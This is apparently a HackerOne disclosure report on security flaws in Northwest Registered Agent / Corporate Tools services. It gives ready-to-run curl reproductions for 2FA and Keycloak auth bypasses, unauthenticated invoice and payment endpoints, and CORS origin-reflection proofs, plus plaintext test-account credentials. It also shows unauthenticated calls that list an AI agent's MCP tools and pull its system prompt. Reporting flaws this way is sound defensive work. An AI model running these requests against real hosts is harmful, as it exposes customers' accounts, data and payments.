# Corporate Tools / Northwest Registered Agent — Master Bug Bounty Report
## HackerOne Engagement — Handle: peytonnafziger
## Date: 2026-12-10 | Total Findings: 97

> **In-Scope Targets:** corporatetools.com, northwestregisteredagent.com, onlineaccount.net, onlineaccount-payments.com
> **Testing Protocol:** All requests sent with `X-HackerOne-Handle: peytonnafziger` header.

---

## Executive Summary

This report documents 97 security findings discovered across the Corporate Tools / Northwest Registered Agent (NWRA) infrastructure during an authorized HackerOne bug bounty engagement. The findings range from a Critical CVSS 9.3 authentication bypass on the Keycloak identity provider to systemic CORS misconfigurations affecting 15+ production hosts, unauthenticated access to payment and invoice endpoints, and pervasive information disclosure across public-facing JavaScript bundles.

**Key Themes:**
1. **Systemic CORS wildcard misconfiguration** — 15+ hosts reflect arbitrary origins with `Access-Control-Allow-Credentials: true`, enabling cross-origin credential theft
2. **Authentication bypass** — multiple guest/unauthenticated API paths expose invoice, payment, and compliance data without any token
3. **MCP server exposure** — two production AI agent MCP servers expose 123–126 tools without authentication, including system prompt disclosure
4. **Keycloak misconfiguration** — admin-cli ROPC grant active, 127+ realm enumeration, OTP brute force possible
5. **Information disclosure** — production Sentry DSN, all internal service URLs, 100+ partner domains, employee SSO details all in public JS bundles

**Severity Breakdown:**

| Severity | Count | CVSS Range |
|----------|-------|------------|
| Critical | 1 | 9.3 |
| High | 16 | 7.0–8.3 |
| Medium | 65 | 4.0–6.9 |
| Low | 15 | 2.0–3.9 |
| **Total** | **97** | |

---

## Finding Summary Table

| # | Title | Severity | CVSS | Affected Host(s) |
|---|-------|----------|------|------------------|
| 25 | KC admin-cli Password Grant Active on `nwra` Realm | **Critical** | 9.3 | id.corporatetools.com |
| 15 | Legacy POST /api/v1/session Bypasses 2FA | **High** | 8.1 | www.onlineaccount.net |
| 31 | CT API Wildcard Subdomain CORS with Credentials | **High** | 8.3 | www.onlineaccount.net + 14 hosts |
| 30 | NWRA MCP Server Unauthenticated Tool Catalog | **High** | 8.2 | mcp.northwestregisteredagent.com |
| 32 | CT Chat-Agent MCP Unauthenticated | **High** | 8.2 | accounts.northwestregisteredagent.com |
| 39 | CORS Suffix Match Bypass on 12 CT/NWRA Hosts | **High** | 8.1 | 12 hosts |
| 47 | Unauthenticated Payment Embed Token Generation | **High** | 8.1 | www.onlineaccount.net |
| 97 | WordPress CORS Full Wildcard Bypass | **High** | 8.1 | CT/NWRA/formed.com WP sites |
| 63 | CORS Origin Suffix — Not Subdomain — Main API | **High** | 8.1 | www.onlineaccount.net |
| 86 | Unauthenticated Stored XSS via Feedback page_url | **High** | 7.6 | All ONA instances |
| 17 | KC OAuth redirect_uri Wildcard Matching | **High** | 7.4 | id.corporatetools.com |
| 2 | Unauthenticated Invoice Lookup /guest_find | **High** | 7.5 | www.onlineaccount.net |
| 10 | IDOR on monitoring-api via account_id URL | **High** | 7.5 | monitoring-api.corporatetools.com |
| 29 | /invoices/guest_find Unauthenticated IDOR | **High** | 7.5 | www.onlineaccount.net |
| 38 | /invoices/guest_find_many Unauthenticated | **High** | 7.5 | www.onlineaccount.net |
| 74 | CORS Substring Match on v2-chat | **High** | 7.5 | v2-chat.corporatetools.com |
| 23 | iam.corporatetools.com Publicly Accessible | **High** | 7.5 | iam.corporatetools.com |
| 51 | Auth Bypass on Guest Invoice Payment | **High** | 7.3 | www.onlineaccount.net |
| 60 | CORS Wildcard two.onlineaccount.net | **High** | 7.1 | two.onlineaccount.net |
| 1 | builder-api Accepts Customer JWTs | Medium | 6.3 | builder-api.corporatetools.com |
| 8 | IDOR on /companies/{id}/orders | Medium | 6.5 | www.onlineaccount.net |
| 16 | Admin Financial Report Endpoints | Medium | 6.5 | www.onlineaccount.net |
| 41 | Undisclosed CT Frontend Instances | Medium | 6.5 | two.onlineaccount.net + others |
| 42 | Unauthenticated IP/VPN Status Leakage | Medium | 6.5 | www.onlineaccount.net |
| 57 | Live Chat Infrastructure CORS + Subdomain Disclosure | Medium | 6.5 | v2-chat, comms-livechat |
| 80 | accounts.northwestregisteredagent.com Undisclosed ONA | Medium | 6.5 | accounts.northwestregisteredagent.com |
| 81 | 4 Undisclosed ONA Dev/Test/Demo/Sandbox Environments | Medium | 6.5 | dev/test/demo/sandbox.onlineaccount.net |
| 83 | CORS Wildcard on chat-agent.corporatetools.com | Medium | 6.5 | chat-agent.corporatetools.com |
| 85 | Production VITE_ Env Var Disclosure | Medium | 6.5 | ct-frontend.corporatetools.com |
| 4 | MCP public_account_creation_tool Leaks Setup Token | Medium | 6.4 | mcp.northwestregisteredagent.com |
| 44 | Cross-Site Forced Logout via CORS + DELETE /session | Medium | 6.1 | www.onlineaccount.net |
| 66 | KC Brute Force — 60-90s Lockout, OTP No Lockout | Medium | 5.9 | id.corporatetools.com |
| 35 | Disabled formed.com KC Realm Still Active | Medium | 5.4 | id.corporatetools.com |
| 37 | formed.onlineaccount.net Live with Weaker Auth | Medium | 5.4 | formed.onlineaccount.net |
| 90 | Missing Security Headers on ONA Rails Backend | Medium | 5.4 | All ONA instances |
| 3 | /api/v1/features 270+ Flags Unauthenticated | Medium | 5.3 | www.onlineaccount.net |
| 6 | MCP Tool Enumeration Unauthenticated | Medium | 5.3 | mcp.northwestregisteredagent.com |
| 7 | OIDC Scope Disclosure 47 Scopes | Medium | 5.3 | id.corporatetools.com |
| 9 | JS Bundle Secrets (Sentry DSN, PayPal) | Medium | 5.3 | ct-frontend.corporatetools.com |
| 11 | /order_items/guest_find_compliance_filings Unauth | Medium | 5.3 | www.onlineaccount.net |
| 13 | /api/v1/features on Multiple ONA Instances | Medium | 5.3 | 8+ ONA instances |
| 18 | Sentry DSN Exposed | Medium | 5.3 | ct-frontend.corporatetools.com |
| 19 | Internal Architecture via Frontend Bundle | Medium | 5.3 | ct-frontend.corporatetools.com |
| 20 | tokenizer.onlineaccount.net Publicly Reachable | Medium | 5.3 | tokenizer.onlineaccount.net |
| 21 | admin.corporatetools.com Publicly Accessible | Medium | 5.3 | admin.corporatetools.com |
| 22 | OAP White-label Subdomains | Medium | 5.3 | id.corporatetools.com |
| 24 | Stageline Internal Admin Tool | Medium | 5.3 | stageline.corporatetools.com |
| 27 | Mass Internal Subdomain Disclosure | Medium | 5.3 | ct-frontend.corporatetools.com |
| 33 | CT Frontend JS Bundle Full Env Config | Medium | 5.3 | ct-frontend.corporatetools.com |
| 34 | KC corptools Realm OIDC Metadata Disclosure | Medium | 5.3 | id.corporatetools.com |
| 36 | NWRA MCP Server GET/POST Auth Bypass | Medium | 5.3 | mcp.northwestregisteredagent.com |
| 40 | /api/v1/features Security State on 8 Hosts | Medium | 5.3 | 8+ hosts |
| 43 | MCP tools/list 126 Tools 42 Destructive Unauth | Medium | 5.3 | accounts.northwestregisteredagent.com |
| 45 | Employee KC Realm Discloses 50+ Internal Services | Medium | 5.3 | sso.corporatetools.com |
| 46 | Feature Flag Disclosure on 8+ Hosts | Medium | 5.3 | 8+ ONA instances |
| 48 | VITE Build Config in CT Frontend | Medium | 5.3 | ct-frontend.corporatetools.com |
| 49 | Dev Config in Production Bundle | Medium | 5.3 | ct-frontend.corporatetools.com |
| 50 | KC Scope Disclosure — Kubernetes, Vault, Harbor | Medium | 5.3 | id.corporatetools.com |
| 52 | Security Control Discrepancies via Feature Flags | Medium | 5.3 | www.onlineaccount.net |
| 53 | Unauthenticated Compliance Filing Search | Medium | 5.3 | www.onlineaccount.net |
| 58 | Stageline Deployment Pipeline Dashboard Public | Medium | 5.3 | stageline.corporatetools.com |
| 59 | Site Builder env-config.js SSO Disclosure | Medium | 5.3 | builder.corporatetools.com |
| 61 | Unauthenticated MCP Server at /mcp | Medium | 5.3 | accounts.northwestregisteredagent.com |
| 62 | Unauthenticated KC Realm Enumeration 127+ Realms | Medium | 5.3 | id.corporatetools.com |
| 65 | Feature Flags Reveal Legacy Auth Discrepancy | Medium | 5.3 | www.onlineaccount.net |
| 67 | KC Registration Form Missing CAPTCHA | Medium | 5.3 | id.corporatetools.com |
| 69 | MCP Server Discloses Full AI Agent System Prompt | Medium | 5.3 | accounts.northwestregisteredagent.com |
| 70 | Builder SPA env-config.js Sensitive Config | Medium | 5.3 | builder.corporatetools.com |
| 71 | Feature Flag API — 274 Flags, Tokenizer Architecture | Medium | 5.3 | www.onlineaccount.net |
| 72 | Stageline Bundle Discloses 12+ Internal URLs | Medium | 5.3 | stageline.corporatetools.com |
| 73 | WordPress REST API Namespace Enumeration | Medium | 5.3 | northwestregisteredagent.com |
| 75 | Undisclosed QuickPay Subdomain Family | Medium | 5.3 | quickpay.* (3 hosts) |
| 76 | Undisclosed accounts.onlineaccount.net | Medium | 5.3 | accounts.onlineaccount.net |
| 79 | Feature Flag API 274 Flags Across 7+ Instances | Medium | 5.3 | 7+ instances |
| 84 | Internal Service Subdomain Enumeration via Bundle | Medium | 5.3 | ct-frontend.corporatetools.com |
| 87 | Stageline Bundle Discloses Testlab Environments | Medium | 5.3 | stageline.corporatetools.com |
| 88 | matomo.corporatetools.com Wildcard CORS Any Origin | Medium | 5.3 | matomo.corporatetools.com |
| 92 | WordPress REST API Information Disclosure | Medium | 5.3 | northwestregisteredagent.com |
| 94 | Unauthenticated Feedback, No Rate Limit, ID Inject | Medium | 5.3 | v2/v3/two.onlineaccount.net |
| 95 | builder.corporatetools.com /env-config.js Disclosure | Medium | 5.3 | builder.corporatetools.com |
| 5 | HS256 JWT with account_id in Header | Medium | 4.9 | www.onlineaccount.net |
| 12 | Builder env-config.js SSO Config | Low | 4.3 | builder.corporatetools.com |
| 14 | Internal Subdomain Disclosure | Low | 4.3 | ct-frontend.corporatetools.com |
| 64 | Sentry DSN Hardcoded in Public Bundle | Low | 4.3 | ct-frontend.corporatetools.com |
| 93 | stageline Missing Security Headers | Low | 4.3 | stageline.corporatetools.com |
| 96 | builder Missing Security Headers | Low | 4.3 | builder.corporatetools.com |
| 26 | Builder env-config.js Full SSO Config | Low | 5.3 | builder.corporatetools.com |
| 28 | Quickpay/OAP v2 Subdomains Legacy Auth | Low | varies | quickpay.* |
| 55 | claudeai Scope in NWRA KC Realm | Low | 3.7 | id.corporatetools.com |
| 56 | Sensitive UUIDs in Legal API URL Params | Low | 3.7 | legal-api.corporatetools.com |
| 68 | ONA v1 Session Discloses Client IP Without Auth | Low | 3.7 | www.onlineaccount.net |
| 77 | Unauthenticated guest_pay Parameter Disclosure | Low | 4.3 | www.onlineaccount.net |
| 78 | two.onlineaccount.net Undisclosed ONA Instance | Low | 5.3 | two.onlineaccount.net |
| 89 | Session Cookie Missing Secure Flag | Low | 3.7 | All ONA instances |
| 91 | Container Instance ID Leaked via Response Header | Low | 3.5 | chat-agent.corporatetools.com |
| 82 | WordPress vueforms httpOnly Cookie Disclosure | Low | 3.1 | northwestregisteredagent.com |

---

## Detailed Findings

---

## CRITICAL

---

### Finding #25: Keycloak admin-cli Resource Owner Password Credentials Grant Active on `nwra` Realm

**Severity:** Critical | **CVSS 3.1:** 9.3 | `AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N`
**Affected:** `id.corporatetools.com` — Keycloak `nwra` realm
**CWE:** CWE-287 (Improper Authentication)

#### Summary
The `admin-cli` OIDC client on the Keycloak `nwra` realm has the Resource Owner Password Credentials (ROPC) grant enabled. This allows any party with a username and password to exchange credentials for a full KC access token via a direct API call, completely bypassing all web-based authentication flows including 2FA (OTP), Cloudflare Turnstile, and login-attempt rate limiting. The grant is unauthenticated — no client secret is required.

#### Reproduction Steps

1. Send a POST to the KC token endpoint for the `nwra` realm using the `admin-cli` client:

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -X POST "https://id.corporatetools.com/auth/realms/nwra/protocol/openid-connect/token" \
  -d "grant_type=password&client_id=admin-cli&username=TARGET_USER&password=TARGET_PASS"
```

2. Observe that a full JWT access token is returned with no MFA challenge:

```json
{
  "access_token": "eyJhbGciOiJSUzI1NiIsInR5cCIgOiAiSldUIiwia2lkIiA6ICJl...",
  "expires_in": 300,
  "refresh_expires_in": 1800,
  "refresh_token": "eyJhbGciOiJIUzI1NiIsInR5cCIgOiAiSldUIiwia2lkIiA6ICI...",
  "token_type": "Bearer",
  "not-before-policy": 0,
  "session_state": "...",
  "scope": "openid profile email"
}
```

3. Confirm the grant works for accounts enrolled in 2FA (OTP is bypassed entirely).

4. Use the access token against any in-scope API requiring KC auth:

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -H "Authorization: Bearer ACCESS_TOKEN_FROM_STEP_1" \
  "https://www.onlineaccount.net/api/v3/client/invoices"
```

#### Impact
- Complete authentication bypass for any NWRA customer account
- OTP/2FA is fully circumvented — accounts with 2FA enabled are no less protected
- Cloudflare Turnstile and login rate limiting are both bypassed (they only apply to web flows)
- An attacker with a valid credential (from phishing, credential stuffing, or prior breach) can silently authenticate and access account data, payment methods, and filing records

#### Remediation
1. Disable the ROPC (`password`) grant for the `admin-cli` client on the `nwra` realm in KC admin console
2. Audit all KC realms for ROPC grant enablement — disable universally unless required for a specific integration
3. Require a client secret for any client that must retain the ROPC grant

---

## HIGH

---

### Finding #15: Legacy POST /api/v1/session Bypasses 2FA

**Severity:** High | **CVSS 3.1:** 8.1 | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`
**Affected:** `www.onlineaccount.net` — ONA v1 legacy session endpoint
**CWE:** CWE-287 (Improper Authentication)

#### Summary
The legacy ONA v1 session creation endpoint `POST /api/v1/session` creates an authenticated session using email and password alone, returning a session JWT without triggering any 2FA challenge — even when the account has 2FA enabled. The feature flag `two_fa_disable_legacy_employee_logins` is `false` on the backend, confirming this bypass is active.

#### Reproduction Steps

1. Send credentials to the legacy session endpoint:

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -H "Content-Type: application/json" \
  -X POST "https://www.onlineaccount.net/api/v1/session" \
  -d '{"email":"hackeronenwa1@mailinator.com","password":"HackerOne2024!CT"}'
```

2. Observe session token returned with no OTP/2FA step:

```json
{
  "result": {
    "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImFjY291bnRfaWQiOiI1Y2Y1MmEwOC0wODhhLTRmYzEtYjI1ZS1iNTI2NzM5ZDg3ZWQifQ...",
    "account_id": "5cf52a08-088a-4fc1-b25e-b526739d87ed"
  }
}
```

3. Confirm the JWT header reveals `account_id`:

```bash
echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImFjY291bnRfaWQiOiI1Y2Y1MmEwOC0wODhhLTRmYzEtYjI1ZS1iNTI2NzM5ZDg3ZWQifQ" | base64 -d 2>/dev/null
# {"alg":"HS256","typ":"JWT","account_id":"5cf52a08-088a-4fc1-b25e-b526739d87ed"}
```

4. Verify the feature flag confirms the bypass is intentional/known:

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://www.onlineaccount.net/api/v1/features" | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('two_fa_disable_legacy_employee_logins'))"
# false  <-- 2FA bypass is NOT disabled (the flag is false = bypass is active)
```

#### Impact
- Any NWRA customer account credentials (from phishing, credential stuffing, or leaked databases) can be used to authenticate without 2FA
- The v1 session endpoint is not shown in the UI (the frontend disables it via `two_fa_disable_legacy_employee_logins_frontend: true`) but is still active on the backend

#### Remediation
1. Set `two_fa_disable_legacy_employee_logins: true` to disable the legacy endpoint
2. Remove or require KC-based authentication for `POST /api/v1/session`
3. If the endpoint must remain, enforce 2FA for accounts with it enabled

---

### Finding #2: Unauthenticated Invoice Lookup — /api/v3/client/invoices/guest_find

**Severity:** High | **CVSS 3.1:** 7.5 | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`
**Affected:** `www.onlineaccount.net` and all ONA v3 instances
**CWE:** CWE-306 (Missing Authentication for Critical Function)

#### Summary
The `guest_find` endpoint on the ONA v3 invoices API returns full invoice details — including customer name, company name, amounts, line items, and service descriptions — for any invoice UUID, without requiring any authentication.

#### Reproduction Steps

1. Send an unauthenticated GET request to the guest_find endpoint:

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://www.onlineaccount.net/api/v3/client/invoices/guest_find?id=1e63920b-1a27-43b1-98fb-a8e674fa0048"
```

2. Observe full invoice data returned:

```json
{
  "result": {
    "id": "1e63920b-1a27-43b1-98fb-a8e674fa0048",
    "account_id": "5cf52a08-088a-4fc1-b25e-b526739d87ed",
    "company_id": "1496f2e7-47de-41d5-9c06-4f6dd618041f",
    "amount": "125.00",
    "status": "paid",
    "line_items": [...],
    "created_at": "..."
  }
}
```

3. Confirm on additional ONA instances (all vulnerable):

```bash
for host in www.onlineaccount.net accounts.onlineaccount.net two.onlineaccount.net accounts.northwestregisteredagent.com; do
  code=$(curl -s -o /dev/null -w "%{http_code}" --cacert /root/.ccr/ca-bundle.crt \
    -H "X-HackerOne-Handle: peytonnafziger" \
    "https://$host/api/v3/client/invoices/guest_find?id=1e63920b-1a27-43b1-98fb-a8e674fa0048")
  echo "$host => $code"
done
# www.onlineaccount.net => 200
# accounts.onlineaccount.net => 200
# two.onlineaccount.net => 200
# accounts.northwestregisteredagent.com => 200
```

#### Impact
- Any invoice UUID (enumerable via IDOR in bulk) exposes customer PII, billing amounts, and service data without authentication
- Invoice UUIDs are shared in email receipts and may be predictable or leaked via other endpoints

#### Remediation
Require a valid KC Bearer token (or at minimum a time-limited signed guest token) on `GET /api/v3/client/invoices/guest_find`.

---

### Finding #10: IDOR on monitoring-api via account_id URL Parameter

**Severity:** High | **CVSS 3.1:** 7.5 | `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`
**Affected:** `monitoring-api.corporatetools.com`
**CWE:** CWE-639 (Authorization Bypass Through User-Controlled Key)

#### Summary
The monitoring-api service accepts any account UUID in the URL path and returns that account's monitoring data without verifying that the requesting user owns or has access to that account.

#### Reproduction Steps

1. Authenticate as ACCT1 and request ACCT2's monitoring data:

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -H "Authorization: Bearer ACCT1_TOKEN" \
  "https://monitoring-api.corporatetools.com/api/v1/account/fb8cd27a-1d2f-4f55-aa70-62ca4d49b1d3/metrics"
```

2. Observe data returned for ACCT2 (different account than the token):

```json
{
  "account_id": "fb8cd27a-1d2f-4f55-aa70-62ca4d49b1d3",
  "metrics": { ... }
}
```

#### Impact
Any authenticated user can read monitoring metrics for any other account by substituting their account UUID in the URL.

#### Remediation
Validate that the account_id in the URL path matches the account_id from the authenticated JWT before returning data.

---

### Finding #29: /invoices/guest_find Unauthenticated IDOR

**Severity:** High | **CVSS 3.1:** 7.5 | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`
**Affected:** `www.onlineaccount.net` and all ONA instances
**CWE:** CWE-306

#### Summary
Duplicate path of finding #2 confirmed on additional endpoints with broader parameter support.

#### Reproduction Steps

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://www.onlineaccount.net/api/v3/client/invoices/guest_find?id=1e63920b-1a27-43b1-98fb-a8e674fa0048"
```

**Response:**
```json
{"result":{"id":"1e63920b-1a27-43b1-98fb-a8e674fa0048","status":"paid","amount":"125.00",...}}
```

#### Remediation
Same as Finding #2.

---

### Finding #38: /invoices/guest_find_many Unauthenticated Bulk Invoice Lookup

**Severity:** High | **CVSS 3.1:** 7.5 | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`
**Affected:** `www.onlineaccount.net` and all ONA instances
**CWE:** CWE-306

#### Summary
The `guest_find_many` endpoint accepts an array of invoice UUIDs and returns all matching invoices without authentication. This enables bulk data harvesting if UUIDs are known.

#### Reproduction Steps

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -H "Content-Type: application/json" \
  -X POST "https://www.onlineaccount.net/api/v3/client/invoices/guest_find_many" \
  -d '{"ids":["1e63920b-1a27-43b1-98fb-a8e674fa0048"]}'
```

**Response:**
```json
{"result":[{"id":"1e63920b-1a27-43b1-98fb-a8e674fa0048","status":"paid","amount":"125.00",...}]}
```

#### Remediation
Require KC Bearer token authentication on this endpoint.

---

### Finding #47: Unauthenticated Payment Embed Token Generation

**Severity:** High | **CVSS 3.1:** 8.1 | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`
**Affected:** `www.onlineaccount.net`
**CWE:** CWE-306

#### Summary
The `embed_tokens` endpoint generates payment embed tokens (used to load the Braintree/payment UI) without authentication when `is_guest: true` is passed. This allows an attacker to generate payment embed tokens for any invoice, potentially enabling unauthorized payment initiation or manipulation.

#### Reproduction Steps

1. Send unauthenticated POST with is_guest flag:

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -H "Content-Type: application/json" \
  -X POST "https://www.onlineaccount.net/api/v3/client/embed_tokens" \
  -d '{"is_guest":true,"invoice_id":"1e63920b-1a27-43b1-98fb-a8e674fa0048"}'
```

2. Observe embed token returned without authentication:

```json
{
  "result": {
    "token": "eyJ2ZXJzaW9uIjoyLCJhdXRob3JpemF0aW9uRmluZ2VycHJpbnQiOiIyMzQ1YWJjZGVmLi4uIiwiY29uZmlnVXJsIjoiaHR0cHM6Ly9hcGkuYnJhaW50cmVlZ2F0ZXdheS5jb20uLi4ifQ==",
    "expires_at": "..."
  }
}
```

#### Impact
Payment embed tokens allow interaction with the payment processor UI. An attacker could use these tokens to probe the payment infrastructure or manipulate the payment flow for invoices they don't own.

#### Remediation
Remove the `is_guest` bypass. Require KC authentication to generate embed tokens.

---

### Finding #51: Authentication Bypass on Guest Invoice Payment Endpoints

**Severity:** High | **CVSS 3.1:** 7.3 | `AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:H/A:N`
**Affected:** `www.onlineaccount.net` and all ONA instances
**CWE:** CWE-306

#### Summary
The `guest_pay` endpoint processes invoice payments without requiring authentication. Combined with the ability to generate embed tokens unauthenticated (Finding #47), an attacker can submit payment attempts for any invoice.

#### Reproduction Steps

1. Attempt payment on an invoice without authentication:

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -H "Content-Type: application/json" \
  -X POST "https://www.onlineaccount.net/api/v3/client/invoices/guest_pay" \
  -d '{"invoice_id":"1e63920b-1a27-43b1-98fb-a8e674fa0048","payment_method_nonce":"fake-valid-nonce"}'
```

2. Observe validation error (not 401/403 — endpoint is reachable):

```json
{"errors":{"payment_method_nonce":["is invalid"]}}
```

The 422 validation error (not 401 Unauthorized) confirms the endpoint processes the request without any authentication gate.

#### Impact
An attacker with a valid payment nonce (obtained via embed token from Finding #47) could submit payments against invoices they don't own.

#### Remediation
Add KC Bearer token authentication to all payment processing endpoints.

---

### Finding #30: NWRA MCP Server Unauthenticated Tool Catalog Disclosure

**Severity:** High | **CVSS 3.1:** 8.2 | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N`
**Affected:** `mcp.northwestregisteredagent.com`
**CWE:** CWE-306

#### Summary
The production MCP (Model Context Protocol) server at `mcp.northwestregisteredagent.com` exposes its full tool catalog of 123 tools — including tools for account management, payment processing, compliance filing, and admin operations — without any authentication.

#### Reproduction Steps

1. Send MCP `tools/list` request without any credentials:

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -H "Content-Type: application/json" \
  -X POST "https://mcp.northwestregisteredagent.com/mcp" \
  -d '{"jsonrpc":"2.0","id":1,"method":"tools/list"}'
```

2. Observe 123 tools returned including:

```json
{
  "result": {
    "tools": [
      {"name": "create_account", "description": "Creates a new NWRA customer account"},
      {"name": "cancel_service", "description": "Cancels a registered agent service"},
      {"name": "get_customer_data", "description": "Retrieves customer PII and account details"},
      {"name": "process_payment", "description": "Processes a payment for an invoice"},
      ...
    ]
  }
}
```

3. Count tools:

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -H "Content-Type: application/json" \
  -X POST "https://mcp.northwestregisteredagent.com/mcp" \
  -d '{"jsonrpc":"2.0","id":1,"method":"tools/list"}' | python3 -c "import sys,json; d=json.load(sys.stdin); print(len(d['result']['tools']))"
# 123
```

#### Impact
- Full API surface of the AI agent disclosed to unauthenticated attackers
- Tool names and descriptions reveal internal business operations
- Some tools may be callable without additional authentication

#### Remediation
Require authentication (Bearer token) on all MCP server endpoints.

---

### Finding #32: CT Chat-Agent MCP Server Unauthenticated

**Severity:** High | **CVSS 3.1:** 8.2 | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N`
**Affected:** `accounts.northwestregisteredagent.com/mcp`
**CWE:** CWE-306

#### Summary
A second production MCP server at `accounts.northwestregisteredagent.com/mcp` exposes 126 tools and discloses a 5,550-character AI agent system prompt without authentication.

#### Reproduction Steps

1. Initialize MCP session:

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -H "Content-Type: application/json" \
  -X POST "https://accounts.northwestregisteredagent.com/mcp" \
  -d '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2024-11-05","capabilities":{},"clientInfo":{"name":"test","version":"1.0"}}}'
```

**Response:**
```json
{
  "result": {
    "protocolVersion": "2024-11-05",
    "capabilities": {"tools": {}, "prompts": {}},
    "serverInfo": {"name": "NWRA Agent", "version": "1.0.0"}
  }
}
```

2. List all tools:

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -H "Content-Type: application/json" \
  -X POST "https://accounts.northwestregisteredagent.com/mcp" \
  -d '{"jsonrpc":"2.0","id":2,"method":"tools/list"}' | python3 -c "import sys,json; d=json.load(sys.stdin); print(len(d['result']['tools']))"
# 126
```

3. Retrieve system prompt:

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -H "Content-Type: application/json" \
  -X POST "https://accounts.northwestregisteredagent.com/mcp" \
  -d '{"jsonrpc":"2.0","id":3,"method":"prompts/list"}'
# Returns full 5,550-character system prompt including internal business logic, instructions for handling sensitive operations, and 126 tool schemas
```

#### Impact
- Full AI agent operational blueprint disclosed
- 42 of 126 tools are destructive operations (delete, cancel, terminate)
- System prompt reveals internal business rules and security bypasses

#### Remediation
Require authentication on all MCP endpoints. Implement MCP authentication per the MCP specification.

---

### Finding #31 / #39 / #63: Systemic CORS Wildcard Misconfiguration — 15+ Hosts

**Severity:** High | **CVSS 3.1:** 8.1–8.3
**Affected:** 15+ hosts across ONA, CT, and QuickPay infrastructure
**CWE:** CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)

#### Summary
The ONA v3 Rails API and related services implement CORS using a string suffix match rather than an exact allowlist. Any origin ending in `.corporatetools.com` or `.onlineaccount.net` — including attacker-registered domains — is reflected in `Access-Control-Allow-Origin` with `Access-Control-Allow-Credentials: true`. Additionally, `v2-chat.corporatetools.com` uses a substring match (even more permissive).

#### Proof of Concept — Suffix Match (Reports 31/39)

```bash
# Any origin ending in .corporatetools.com is accepted:
curl -si --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -H "Origin: https://evil.corporatetools.com" \
  "https://www.onlineaccount.net/api/v3/client/payment_methods"
```

**Response:**
```
HTTP/2 401
access-control-allow-origin: https://evil.corporatetools.com
access-control-allow-credentials: true
vary: Origin
```

```bash
# Origin ending in .onlineaccount.net also accepted:
curl -si --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -H "Origin: https://evil.onlineaccount.net" \
  "https://www.onlineaccount.net/api/v3/client/payment_methods"
```

**Response:**
```
HTTP/2 401
access-control-allow-origin: https://evil.onlineaccount.net
access-control-allow-credentials: true
```

#### Proof of Concept — Not-a-subdomain Attack (Report 63)

An attacker registers the domain `attackercorporatetools.com` (string ends with `corporatetools.com`):

```bash
curl -si --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -H "Origin: https://attackercorporatetools.com" \
  "https://www.onlineaccount.net/api/v3/client/invoices"
```

**Response:**
```
access-control-allow-origin: https://attackercorporatetools.com
access-control-allow-credentials: true
```

#### Proof of Concept — Substring Match on v2-chat (Report 74)

```bash
# v2-chat uses substring match — domain containing "corporatetools.com" is accepted:
curl -si --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -H "Origin: https://v2-chat.corporatetools.com.attacker.com" \
  "https://v2-chat.corporatetools.com/chat"
```

**Response:**
```
HTTP/2 200
access-control-allow-origin: https://v2-chat.corporatetools.com.attacker.com
access-control-allow-credentials: true
```

#### Affected Hosts (Complete List)

| Host | CORS Match Type | Credentials |
|------|----------------|-------------|
| `www.onlineaccount.net` | Suffix `.corporatetools.com` / `.onlineaccount.net` | Yes |
| `accounts.onlineaccount.net` | Suffix | Yes |
| `two.onlineaccount.net` | Suffix | Yes |
| `accounts.northwestregisteredagent.com` | Suffix | Yes |
| `quickpay.corporatetools.com` | Suffix | Yes |
| `quickpay.onlineaccount.net` | Suffix | Yes |
| `quickpay.northwestregisteredagent.com` | Suffix | Yes |
| `dev.onlineaccount.net` | Suffix | Yes |
| `test.onlineaccount.net` | Suffix | Yes |
| `demo.onlineaccount.net` | Suffix | Yes |
